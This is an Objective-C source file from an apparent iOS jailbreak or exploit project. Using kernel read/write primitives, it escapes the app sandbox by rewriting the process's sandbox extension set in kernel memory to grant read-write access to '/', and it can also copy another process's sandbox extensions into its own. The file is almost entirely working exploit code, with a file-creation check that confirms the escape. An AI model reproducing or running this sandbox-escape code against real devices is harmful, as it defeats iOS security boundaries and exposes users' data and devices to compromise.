//
//  sandbox.m
//  Cofi
//
//  Created by seo on 4/6/26.
//

#import <Foundation/Foundation.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <stdbool.h>
#import <stdint.h>
#import <stddef.h>

#import "sandbox.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/krw.h"
#import "../kexploit/kutils.h"
#import "../kexploit/vnode.h"
#import "../kexploit/offsets.h"
#import "sandbox_structs.h"

// The original idea is from https://x.com/CrazyMind90/status/2040484080622465056
// Kudos to CrazyMind90 for revealing new sbx escape technique!
// This is almost same behavior with sandbox_extension_consume with r/w on root
// Confirmed works on iPhone 14 Pro/17.2.1, iPhone SE3/26.0
#define EXT_SET_SLOTS 16

// A candidate extension_set is trusted only when one of its class nodes
// carries a name containing "sandbox" — this is what keeps foreign policies'
// per-label data out of the write paths.
static bool ext_set_has_sandbox_class(uint64_t ext_set_kptr) {
    if (!ext_set_kptr || !is_kaddr_valid(ext_set_kptr))
        return false;
    struct extension_set ext_set = {0};
    kreadbuf(ext_set_kptr, &ext_set, sizeof(struct extension_set));
    for (int i = 0; i < EXT_SET_SLOTS; i++) {
        uint64_t node_kptr = (uint64_t)ext_set.type_buckets[i];
        for (int hop = 0; hop < 8 && node_kptr && is_kaddr_valid(node_kptr); hop++) {
            struct extension_class_node node = {0};
            kreadbuf(node_kptr, &node, sizeof(node));
            char name[0x40] = {0};
            if ((uint64_t)node.class_name && is_kaddr_valid((uint64_t)node.class_name))
                kreadbuf((uint64_t)node.class_name, name, sizeof(name) - 1);
            if (strstr(name, "sandbox") != NULL)
                return true;
            uint64_t next = (uint64_t)node.next;
            if (!next || next == node_kptr)
                break;
            node_kptr = next;
        }
    }
    return false;
}

// The sandbox policy's slot index inside mac_label.l_perpolicy is
// registration-order dependent and is NOT fixed at [1]: on iPhone 12 / iOS
// 16.6 l_perpolicy[1] holds a foreign policy's data (and -1 for SpringBoard).
// So the label is probed slot by slot and a candidate extension_set is
// accepted only when it semantically looks like a sandbox set (its class
// nodes carry names containing "sandbox"). Device evidence: chain log
// 2026-12-05 17:47 (fix4 build).
#define SANDBOX_LABEL_SLOT_MAX 16
static uint32_t gSandboxPolicySlot = UINT32_MAX;

// Probe l_perpolicy[0..15]; returns the extension_set of the slot whose class
// nodes contain "sandbox" names. 0 when none qualifies.
static uint64_t sandbox_find_ext_set(uint64_t label) {
    if (!label || !is_kaddr_valid(label))
        return 0;
    for (uint32_t slot = 0; slot < SANDBOX_LABEL_SLOT_MAX; slot++) {
        uint64_t sbx = kread_ptr(label + off_label_l_perpolicy_amfi + 8 * slot);
        if (!sbx || !is_kaddr_valid(sbx))
            continue;
        struct sandbox_label sbx_lbl = {0};
        kreadbuf(sbx, &sbx_lbl, sizeof(struct sandbox_label));
        uint64_t ext_set_kptr = (uint64_t)sbx_lbl.extension_set;
        if (!ext_set_kptr || !is_kaddr_valid(ext_set_kptr))
            continue;
        struct extension_set ext_set = {0};
        kreadbuf(ext_set_kptr, &ext_set, sizeof(struct extension_set));
        bool looks_sandbox = false;
        for (int i = 0; i < 16 && !looks_sandbox; i++) {
            uint64_t node_kptr = (uint64_t)ext_set.type_buckets[i];
            for (int hop = 0; hop < 8 && node_kptr && is_kaddr_valid(node_kptr); hop++) {
                struct extension_class_node node = {0};
                kreadbuf(node_kptr, &node, sizeof(node));
                char name[0x40] = {0};
                if ((uint64_t)node.class_name && is_kaddr_valid((uint64_t)node.class_name))
                    kreadbuf((uint64_t)node.class_name, name, sizeof(name) - 1);
                if (strstr(name, "sandbox") != NULL) {
                    looks_sandbox = true;
                    break;
                }
                uint64_t next = (uint64_t)node.next;
                if (!next || next == node_kptr)
                    break;
                node_kptr = next;
            }
        }
        if (looks_sandbox) {
            if (gSandboxPolicySlot == UINT32_MAX || gSandboxPolicySlot != slot)
                printf("[sandbox] live policy slot: %u ext_set=%#llx\n", slot, ext_set_kptr);
            gSandboxPolicySlot = slot;
            return ext_set_kptr;
        }
    }
    return 0;
}

// Patch every FILE-type extension of our own extension set to point at "/"
// with class com.apple.app-sandbox.read-write, fill empty hash slots with a
// patched class node (FilzaJailedDS approach), then verify with a real open.
static int sandbox_patch_ext_set(uint64_t ext_set_kptr) {
    struct extension_set ext_set = {0};
    kreadbuf(ext_set_kptr, &ext_set, sizeof(struct extension_set));

    __block int patched = 0;
    uint64_t exemplar = 0;

    for (int i = 0; i < 16; i++) {
        uint64_t node_kptr = (uint64_t)ext_set.type_buckets[i];
        for (int hop = 0; hop < 64 && node_kptr && is_kaddr_valid(node_kptr); hop++) {
            struct extension_class_node ext_class_node = {0};
            kreadbuf(node_kptr, &ext_class_node, sizeof(ext_class_node));

            uint64_t ext_kptr = (uint64_t)ext_class_node.ext_list_head;
            if (ext_kptr && is_kaddr_valid(ext_kptr)) {
                struct extension ext = {0};
                kreadbuf(ext_kptr, &ext, sizeof(ext));
                uint64_t path_buf = (uint64_t)ext.data_ptr;
                char cur[0x20] = {0};
                // Only touch FILE extensions whose data pointer really holds a
                // path string — this is what makes foreign/wrong candidates safe.
                if (ext.type == 0 && path_buf && is_kaddr_valid(path_buf)) {
                    kreadbuf(path_buf, cur, sizeof(cur) - 1);
                    if (cur[0] == '/') {
                        uint8_t root_path[] = { '/', '\0' };
                        kwritebuf(path_buf, root_path, 2);

                        const char *new_class = "com.apple.app-sandbox.read-write";
                        kwritebuf(path_buf + 2, (void *)new_class, strlen(new_class) + 1);

                        uint8_t cn_buf[0x20];
                        kreadbuf(node_kptr, cn_buf, 0x20);
                        *(uint64_t *)(cn_buf + offsetof(struct extension_class_node, class_name)) = path_buf + 2;
                        kwrite_zone_element(node_kptr, cn_buf, 0x20);

                        kwrite64(ext_kptr + offsetof(struct extension, path_len), 1);
                        kwrite8(ext_kptr + offsetof(struct extension, file.consumed), 1);
                        kwrite8(ext_kptr + offsetof(struct extension, file.storage_class), SC_ISSUED);

                        struct stat st;
                        stat("/", &st);
                        kwrite32(ext_kptr + offsetof(struct extension, file.st_dev), (uint32_t)st.st_dev);
                        kwrite64(ext_kptr + offsetof(struct extension, st_ino), (uint64_t)st.st_ino);

                        exemplar = node_kptr;
                        patched++;
                    }
                }
            }

            uint64_t next = (uint64_t)ext_class_node.next;
            if (!next || !is_kaddr_valid(next) || next == node_kptr)
                break;
            node_kptr = next;
        }
    }

    if (!patched)
        return -1;

    // Fill empty hash slots with the patched class node so every lookup path
    // resolves to the root extension (device-proven trick from FilzaJailedDS).
    if (exemplar) {
        for (int i = 0; i < 16; i++) {
            uint64_t h = kread64(ext_set_kptr + 8 * i);
            if (!h || !is_kaddr_valid(h))
                kwrite64(ext_set_kptr + 8 * i, exemplar);
        }
    }

    // Ground truth: actually create a file outside the old sandbox.
    int fd = open("/private/var/mobile/.sbx_test", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        close(fd);
        unlink("/private/var/mobile/.sbx_test");
        printf("[sandbox] escaped: %d extension(s) patched\n", patched);
        return 0;
    }
    printf("[sandbox] patched %d ext(s) but open(/var/mobile) failed (errno=%d)\n", patched, errno);
    return -1;
}

int patch_sandbox_ext(void) {
    uint64_t label = 0;
    uint64_t proc = proc_self();
    if (proc)
        label = proc_get_cred_label(proc);
    if (!label) {
        // iOS 15/16 bootstrap: our cred hangs off the rw socket (so_cred) —
        // no proc_self/allproc needed at this stage of the chain.
        uint64_t cred = kutils_cred_for_sandbox_bootstrap();
        if (cred) {
            label = kread_ptr(cred + off_ucred_cr_label);
            printf("[sandbox] socket-cred bootstrap: cred=%#llx label=%#llx\n", cred, label);
        }
    }
    if (!label || !is_kaddr_valid(label)) {
        printf("[sandbox] no usable label: proc=%#llx label=%#llx\n", proc, label);
        return -1;
    }

    // If a previous run discovered the live slot, try it first.
    if (gSandboxPolicySlot != UINT32_MAX) {
        uint64_t sbx = kread_ptr(label + off_label_l_perpolicy_amfi + 8 * gSandboxPolicySlot);
        if (sbx && is_kaddr_valid(sbx)) {
            struct sandbox_label sbx_lbl = {0};
            kreadbuf(sbx, &sbx_lbl, sizeof(struct sandbox_label));
            uint64_t es = (uint64_t)sbx_lbl.extension_set;
            if (es && is_kaddr_valid(es) && sandbox_patch_ext_set(es) == 0)
                return 0;
        }
    }

    // Full probe: slots 0..15, semantically validated.
    uint64_t ext_set_kptr = sandbox_find_ext_set(label);
    if (!ext_set_kptr) {
        printf("[sandbox] no l_perpolicy slot yielded a sandbox ext set (label=%#llx)\n", label);
        return -1;
    }
    if (sandbox_patch_ext_set(ext_set_kptr) != 0)
        return -1;
    if (check_sandbox_var_rw() == -1)
        return -1;
    return 0;
}

int check_sandbox_var_rw(void) {
    pid_t pid = getpid();
    int r = sandbox_check(pid, "file-read-data",  SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    int w = sandbox_check(pid, "file-write-data", SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    return (r == 0 && w == 0) ? 0 : -1;
}

int borrow_sandbox_ext(const char* process) {
    if (!process) return -1;

    uint64_t victim_proc = proc_find_by_name(process);
    if (!victim_proc || victim_proc == (uint64_t)-1 || !is_kaddr_valid(victim_proc)) {
        printf("borrow_sandbox_ext: process not found: %s proc=0x%llx\n",
               process, victim_proc);
        return -1;
    }

    uint64_t self_label = proc_get_cred_label(proc_self());
    if (!self_label || !is_kaddr_valid(self_label)) {
        printf("borrow_sandbox_ext: invalid self label=0x%llx\n", self_label);
        return -1;
    }
    // Reuse the semantically-validated slot probe instead of assuming slot 1.
    uint64_t self_ext_set_kptr = sandbox_find_ext_set(self_label);
    if (!self_ext_set_kptr) {
        printf("borrow_sandbox_ext: no sandbox ext set for self (label=0x%llx)\n", self_label);
        return -1;
    }
    printf("self_sbx_lbl->ext_set = 0x%llx (slot %u)\n", self_ext_set_kptr, gSandboxPolicySlot);

    uint64_t victim_label = proc_get_cred_label(victim_proc);
    if (!victim_label || !is_kaddr_valid(victim_label)) {
        printf("borrow_sandbox_ext: invalid victim label for %s label=0x%llx\n",
               process, victim_label);
        return -1;
    }
    // Victim's sandbox label: use the slot discovered on self (the policy slot
    // index is global, same for every label).
    uint64_t victim_sbx = 0;
    if (gSandboxPolicySlot != UINT32_MAX)
        victim_sbx = kread_ptr(victim_label + off_label_l_perpolicy_amfi + 8 * gSandboxPolicySlot);
    if (!victim_sbx || !is_kaddr_valid(victim_sbx))
        victim_sbx = kread_ptr(victim_label + off_label_l_perpolicy_amfi + 8 * 1);
    if (!victim_sbx || !is_kaddr_valid(victim_sbx)) {
        printf("borrow_sandbox_ext: invalid victim sandbox for %s sandbox=0x%llx\n",
               process, victim_sbx);
        return -1;
    }
    
    struct sandbox_label victim_sbx_lbl = {0};
    kreadbuf(victim_sbx, &victim_sbx_lbl, sizeof(struct sandbox_label));
    uint64_t victim_ext_set_kptr = (uint64_t)victim_sbx_lbl.extension_set;
    printf("victim_sbx_lbl->ext_set = 0x%llx\n", victim_ext_set_kptr);
    if (!victim_ext_set_kptr || !is_kaddr_valid(victim_ext_set_kptr)) {
        printf("borrow_sandbox_ext: invalid victim extension set for %s ext=0x%llx\n",
               process, victim_ext_set_kptr);
        return -1;
    }
    
    
    struct extension_set self_ext_set = {0};
    kreadbuf(self_ext_set_kptr, &self_ext_set, sizeof(struct extension_set));
    struct extension_set victim_ext_set = {0};
    kreadbuf(victim_ext_set_kptr, &victim_ext_set, sizeof(struct extension_set));
    // Never install foreign pointers into our live ext_set without semantic
    // validation — the kernel walks these chains on every sandbox check.
    if (!ext_set_has_sandbox_class(victim_ext_set_kptr)) {
        printf("borrow_sandbox_ext: victim ext_set=%#llx has no sandbox classes\n",
               victim_ext_set_kptr);
        return -1;
    }
    
    for(int i = 0; i < EXT_SET_SLOTS; i++) {
        uint64_t what = kread64(victim_ext_set_kptr + 8 * i);
        kwrite64(self_ext_set_kptr + 8 * i, what);
    }
    
    return 0;
}
